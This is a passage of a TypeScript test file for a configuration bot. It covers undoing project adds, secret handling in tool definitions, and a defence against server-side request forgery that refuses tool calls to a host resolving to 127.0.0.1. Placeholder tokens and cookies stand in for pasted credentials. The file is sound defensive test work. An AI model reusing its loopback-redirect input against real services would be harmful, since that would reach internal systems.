  assert.equal(why(theirs).replace('harborsite', '<slug>'), why(none).replace('nowhere', '<slug>'), 'word for word as a project laptop does not have');
  // Nor once the add of a project of Bluefin was undone: from afar nothing says it was ever there.
  const gone = step(step({ config: before, history: [] }, add({ organisation: 'bluefin' }), NODE, onLaptop()), UNDO_ADD, NODE, onLaptop());
  assert.deepEqual(fits(UNDO_ADD, NODE, gone.config, gone.history, fromServer()), { ok: false, why: '`laptop` has no project `clientsite`' });
  // In no organisation's name too; Owen on laptop may.
  assert.equal(fits(ask.edit, ask.on, s.config, s.history, fromServer({ org: undefined, sandboxes: ['caldora'] })).ok, false);
  assert.deepEqual(fits(ask.edit, ask.on, s.config, s.history, onLaptop({ sandboxes: ['caldora'] })), { ok: true });
  // A project of Bluefin added on laptop is the ask's to undo from afar; one of none is not (own-organisation: such an
  // ask undoes only the add of a project of its organisation), nor one of none on a node whose own organisation is Harbor.
  const ours = step({ config: before, history: [] }, add({ organisation: 'bluefin' }), NODE, onLaptop());
  assert.deepEqual(fits(UNDO_ADD, NODE, ours.config, ours.history, fromServer()), { ok: true });
  const local = step({ config: before, history: [] }, add(), NODE, onLaptop());
  assert.deepEqual(fits(UNDO_ADD, NODE, local.config, local.history, fromServer()), { ok: false, why: '`laptop` has no project `clientsite`' });
  assert.deepEqual(fits(UNDO_ADD, NODE, local.config, local.history, fromServer({ own: 'harbor' })), { ok: false, why: '`laptop` has no project `clientsite`' });
  // Where Bluefin is laptop's own organisation, the project of none is Bluefin's at run time, and the ask's to undo.
  assert.deepEqual(fits(UNDO_ADD, NODE, local.config, local.history, fromServer({ own: 'bluefin' })), { ok: true });
});

test("fits: 'Undo once the add is undone' — Owen's second `undo project:clientsite` on vm is refused: vm has no project clientsite, and `aven add` makes it again", () => {
  let s = added();
  s = step(s, UNDO_ADD, NODE, onVm());
  const again = undoAsk(project('clientsite'), s.history);
  assert.deepEqual(again, { on: NODE, edit: UNDO_ADD });
  assert.deepEqual(fits(again.edit, again.on, s.config, s.history, onVm()), { ok: false, why: '`vm` has no project `clientsite`: `aven add` makes it again' });
  // And the add, asked again, makes it anew.
  assert.deepEqual(fits(ADD_CLIENTSITE, NODE, s.config, s.history, onVm()), { ok: true });
});

test('fits refuses: the undo of an add once the project was changed by hand since the add', () => {
  const s = added(add({ organisation: 'bluefin', plug: ['tracker', 'server/monitoring'] }));
  const byHand = (change: (p: ProjectJson) => ProjectJson): ConfigJson => ({ ...s.config, projects: s.config.projects.map((p) => (p.slug === 'clientsite' ? change(p) : p)) });
  const cases: [string, ConfigJson][] = [
    ['a field its operators set', byHand((p) => ({ ...p, gitFlow: 'direct' }))],
    ['another repository', byHand((p) => ({ ...p, repos: [...(p.repos as string[]), 'bluefin/clientsite-theme'] }))],
    ['a tool taken out', byHand((p) => ({ ...p, tools: ['tracker'] }))],
    ['its organisation', byHand(({ organisation: _, ...p }) => p)],
  ];
  for (const [what, config] of cases) {
    refused(UNDO_ADD, NODE, config, s.history, onVm(), /^`clientsite` was changed outside the bot since its add, so it is not what the add left: removing `clientsite` is the work of `vm`'s operators in the files$/);
    assert.ok(what);
  }
  // Written again in another order, it is what the add left: its tools as a set, its fields as values.
  const reordered = byHand(({ slug, repos, organisation, tools }) => ({ tools: [...tools!].reverse(), organisation, repos, slug }));
  assert.deepEqual(fits(UNDO_ADD, NODE, reordered, s.history, onVm()), { ok: true });
});

test("fits refuses: a project's own `undo` whose last line is its add, naming `node`", () => {
  const s = added();
  assert.deepEqual(fits({ undo: true }, project('clientsite'), s.config, s.history, onVm()), {
    ok: false,
    why: 'the last change of `clientsite` is its add, and taking a project out is a change of `node`, not of `project:clientsite`',
  });
  // And the undo of an add asked on the project.
  refused(UNDO_ADD, project('clientsite'), s.config, s.history, onVm(), /^the undo of an add is a change of `node`, not of `project:clientsite`$/);
});

test("undoAsk: a typed undo is the node's while the project's last line is the node's, and the project's once a change of its tools follows", () => {
  let s = added();
  assert.deepEqual(undoAsk(project('clientsite'), s.history), { on: NODE, edit: UNDO_ADD });
  // A project named with its node is left as typed: only that node's history says which undo it is (D19), and it
  // asks this again with its own name taken off. On laptop, the add of laptop's own clientsite does not send
  // `project:vm/clientsite` to vm's `node`; nor does vm's own line, named so.
  const laptopOwn = step({ config: LAPTOP, history: [] }, add(), NODE, onLaptop());
  assert.deepEqual(undoAsk(project('clientsite'), laptopOwn.history), { on: NODE, edit: UNDO_ADD });
  for (const history of [laptopOwn.history, s.history]) {
    assert.deepEqual(undoAsk(project('clientsite', 'vm'), history), { on: project('clientsite', 'vm'), edit: { undo: true } });
  }
  s = step(s, { plug: 'tracker' }, project('clientsite'), onVm());
  assert.deepEqual(undoAsk(project('clientsite'), s.history), { on: project('clientsite'), edit: { undo: true } });
  // That undo gives back the tools the add wrote, and the project's own undos go on from there: the add is no
  // longer its last change, so the node's undo of it does not fit.
  s = step(s, { undo: true }, project('clientsite'), onVm());
  assert.deepEqual(toolsOf(s.config, 'clientsite'), ['server/monitoring']);
  assert.deepEqual(undoAsk(project('clientsite'), s.history), { on: project('clientsite'), edit: { undo: true } });
  refused(UNDO_ADD, NODE, s.config, s.history, onVm(), /^the last change of `clientsite` in the history is not its add: removing `clientsite` is the work of `vm`'s operators in the files$/);
  // A project its operators wrote in the files: its own undo, and the node's has no add to undo. A definition's
  // line on the node names no project and counts for none.
  const defined = step({ config: FRESH_VM, history: [] }, { define: { ...TRACKER, name: 'issues' } }, NODE, onVm());
  assert.deepEqual(undoAsk(project('ops'), defined.history), { on: project('ops'), edit: { undo: true } });
  refused({ undo: true, project: 'ops' }, NODE, defined.config, defined.history, onVm(), /^the last change of `ops` in the history is not its add/);
});

test('apply throws on the undo of an add of no project: fits comes first', () => {
  assert.throws(() => apply(UNDO_ADD, NODE, FRESH_VM, []), /no project clientsite to take out/);
});

// ── a definition does not inherit an earlier tool's secrets (review of 1.3) ──────────────────────

test("fits refuses: a definition named as a tool whose secrets this machine still keeps, saying to unset them first", () => {
  const keeps = (tool: string): boolean => tool === 'tracker';
  assert.deepEqual(define({}, at('server', { keepsSecrets: keeps })), {
    ok: false,
    why: "`server` still keeps secrets of an earlier tool named `tracker`, and a new tool must not inherit them: unset them first on `server` with `aven secret unset tracker <NAME>`, then define it",
  });
  assert.deepEqual(define({ name: 'issues' }, at('server', { keepsSecrets: keeps })), { ok: true });
  // A token pasted into the same definition is told as exposed first: that answer cannot wait.
  refusedDefinition({ headers: { Authorization: `Bearer ${TOKEN}` } }, /^header `Authorization` holds a credential: treat it as exposed/, at('server', { keepsSecrets: keeps }));
  // Absent, it is not checked.
  assert.deepEqual(define({}), { ok: true });
});

test("fits: 'A token in the chat' — the answer says to define the tool naming `${secret:NAME}`, and only then `aven secret set`, which takes a defined tool alone", () => {
  const order = /, and define the tool with the credential named `\$\{secret:NAME\}` in a header, then put its value on `server` with `aven secret set tracker NAME`$/;
  for (const headers of [{ Authorization: `Bearer ${TOKEN}` }, { 'X-Api-Key': 'k3y-0f-the-tracker' }, { Cookie: 'session=7Hq2mZ9pL4xR1aa' }]) {
    const w = why(define({ headers }));
    assert.match(w, order);
    assert.doesNotMatch(w, /\bfirst\b|\bbefore\b/, 'nothing asks for the value before the tool is defined');
  }
  // The bot's own setting in a header is answered with the same two steps, in the same order.
  assert.match(why(define({ headers: { Authorization: 'Bearer ${SLACK_BOT_TOKEN}' } })), / — define the tool with the credential named `\$\{secret:NAME\}` in a header, then put its value on `server` with `aven secret set tracker NAME`$/);
});

// ── 5.3 the tools whose definition an ask wrote ──────────────────────────────────────────────────

test('writtenByAsk: a tool an ask defined, while the file holds the `after` of its line; not one edited by hand since; one redefined by a later ask, by the later line; never one no ask defined', () => {
  const withTracker = (c: ConfigJson, d: ToolDefinition): ConfigJson => ({ ...c, tools: (c.tools ?? []).map((t) => (t.name === 'tracker' ? d : t)) });
  // `A new tool`: tracker defined on server and plugged into shop; monitoring and orders are in the file by hand.
  let s: State = { config: SERVER, history: [] };
  s = step(s, { define: TRACKER }, NODE, at('server'));
  s = step(s, { plug: 'tracker' }, project('shop'), at('server'));
  assert.deepEqual(writtenByAsk(s.config, s.history), new Set(['tracker']));
  assert.deepEqual(writtenByAsk(withTracker(s.config, { headers: TRACKER.headers, url: TRACKER.url, name: 'tracker' }), s.history), new Set(['tracker']), 'the key order counts for nothing');
  // Edited by hand since: the operator's, whatever it now points at.
  assert.deepEqual(writtenByAsk(withTracker(s.config, { ...TRACKER, url: 'https://tracker.internal.example/mcp' }), s.history), new Set());
  assert.deepEqual(writtenByAsk(withTracker(s.config, { ...TRACKER, risky: false }), s.history), new Set(), 'any field added by hand');
  // Taken out by hand, then defined again by a later ask at another address: the later line decides.
  const out: ConfigJson = { ...s.config, tools: s.config.tools!.filter((t) => t.name !== 'tracker') };
  const later = { ...TRACKER, url: 'https://tracker-v2.example/mcp' };
  const again = step({ config: out, history: s.history }, { define: later }, NODE, at('server'));
  assert.deepEqual(writtenByAsk(again.config, again.history), new Set(['tracker']));
  assert.deepEqual(writtenByAsk(withTracker(again.config, TRACKER), again.history), new Set(), 'the first ask\'s definition put back by hand is not the last line\'s');
  // Never defined by an ask: a tool the history names nowhere, or only on a project's line.
  assert.deepEqual(writtenByAsk(s.config, []), new Set());
  assert.deepEqual(writtenByAsk(withTracker(s.config, TRACKER), s.history.filter((l) => l.on !== 'node')), new Set(), 'a plug is no definition');
  assert.deepEqual(writtenByAsk(LAPTOP, s.history), new Set(), 'notes, written by hand on laptop');
});

test('writtenByAsk from the ask to the call — a tool an ask defined (fits, apply) whose host name resolves to 127.0.0.1 is refused at its first call and at its listing, no connection attempted; the same host edited in by hand into another ask\'s definition is called', async () => {
  const host = 'tracker.bluefin.example';
  let s: State = { config: SERVER, history: [] };
  s = step(s, { define: { ...TRACKER, url: `https://${host}/mcp` } }, NODE, at('server'));
  s = step(s, { define: { ...TRACKER, name: 'wiki', url: 'https://wiki.example/mcp' } }, NODE, at('server'));
  // The operator points `wiki` at the same host by hand: from then on the definition is theirs.
  const file: ConfigJson = { ...s.config, tools: s.config.tools!.map((t) => (t.name === 'wiki' ? { ...t, url: `https://${host}/mcp` } : t)) };
  const asks = writtenByAsk(file, s.history);
  assert.deepEqual(asks, new Set(['tracker']));
  const tools = parseNodeTools(file.tools);
  const [tracker, wiki] = (['tracker', 'wiki'] as const).map((n) => tools.find((t) => t.name === n)!);
  const sent: string[] = []; // what the injected `fetch` carried: the way the hand-written one goes
  const fetchFn = (async (u: string | URL | Request, init?: RequestInit) => {
    const m = JSON.parse(String(init?.body)) as { id?: number; method: string };
    sent.push(`${String(u)} ${m.method}`);
    if (m.method === 'notifications/initialized') return new Response(null, { status: 202 });
    return Response.json({ jsonrpc: '2.0', id: m.id, result: m.method === 'initialize' ? {} : m.method === 'tools/list' ? { tools: [{ name: 'search' }] } : { content: [{ type: 'text', text: 'found' }] } });
  }) as typeof fetch;
  const asked: string[] = [];
  const d: NodeToolDeps = {
    env: {},
    secretValue: () => TOKEN,
    tokens: createNodeToolTokens({}),
    fetchFn,
    resolve: async (h) => (asked.push(h), [{ address: '127.0.0.1', family: 4 }]), // as the system's would have it
    byAsk: (t) => asks.has(t),
  };
  const attempts: string[] = [];
  const see = (m: unknown): void => void (m as { socket: Socket }).socket.on('connectionAttempt', (ip: string) => attempts.push(ip));
  dc.subscribe('net.client.socket', see);
  try {
    const why = `the server's host \`${host}\` resolves to an address inside the network (\`127.0.0.1\`): a tool an ask defined is never connected there, and nothing was sent; a tool that must reach it is written by hand`;
    const refused = [await callNodeTool(tracker!, 'search', {}, 5000, d), await listNodeTool(tracker!, 5000, d)];
    assert.deepEqual(refused, [{ content: [{ type: 'text', text: why }], isError: true }, { ok: false, reason: why }]);
    assert.ok(!JSON.stringify(refused).includes(TOKEN), 'never the credential');
    assert.deepEqual([attempts, sent, asked], [[], [], [host, host]], 'resolved and refused: no connection attempted, nothing sent');
    assert.deepEqual(await callNodeTool(wiki!, 'search', {}, 5000, d), { content: [{ type: 'text', text: 'found' }] });
    assert.deepEqual(sent, ['initialize', 'notifications/initialized', 'tools/call'].map((m) => `https://${host}/mcp ${m}`));
    assert.deepEqual(asked, [host, host], 'the hand-written one is not checked');
  } finally {
    dc.unsubscribe('net.client.socket', see);
  }
});
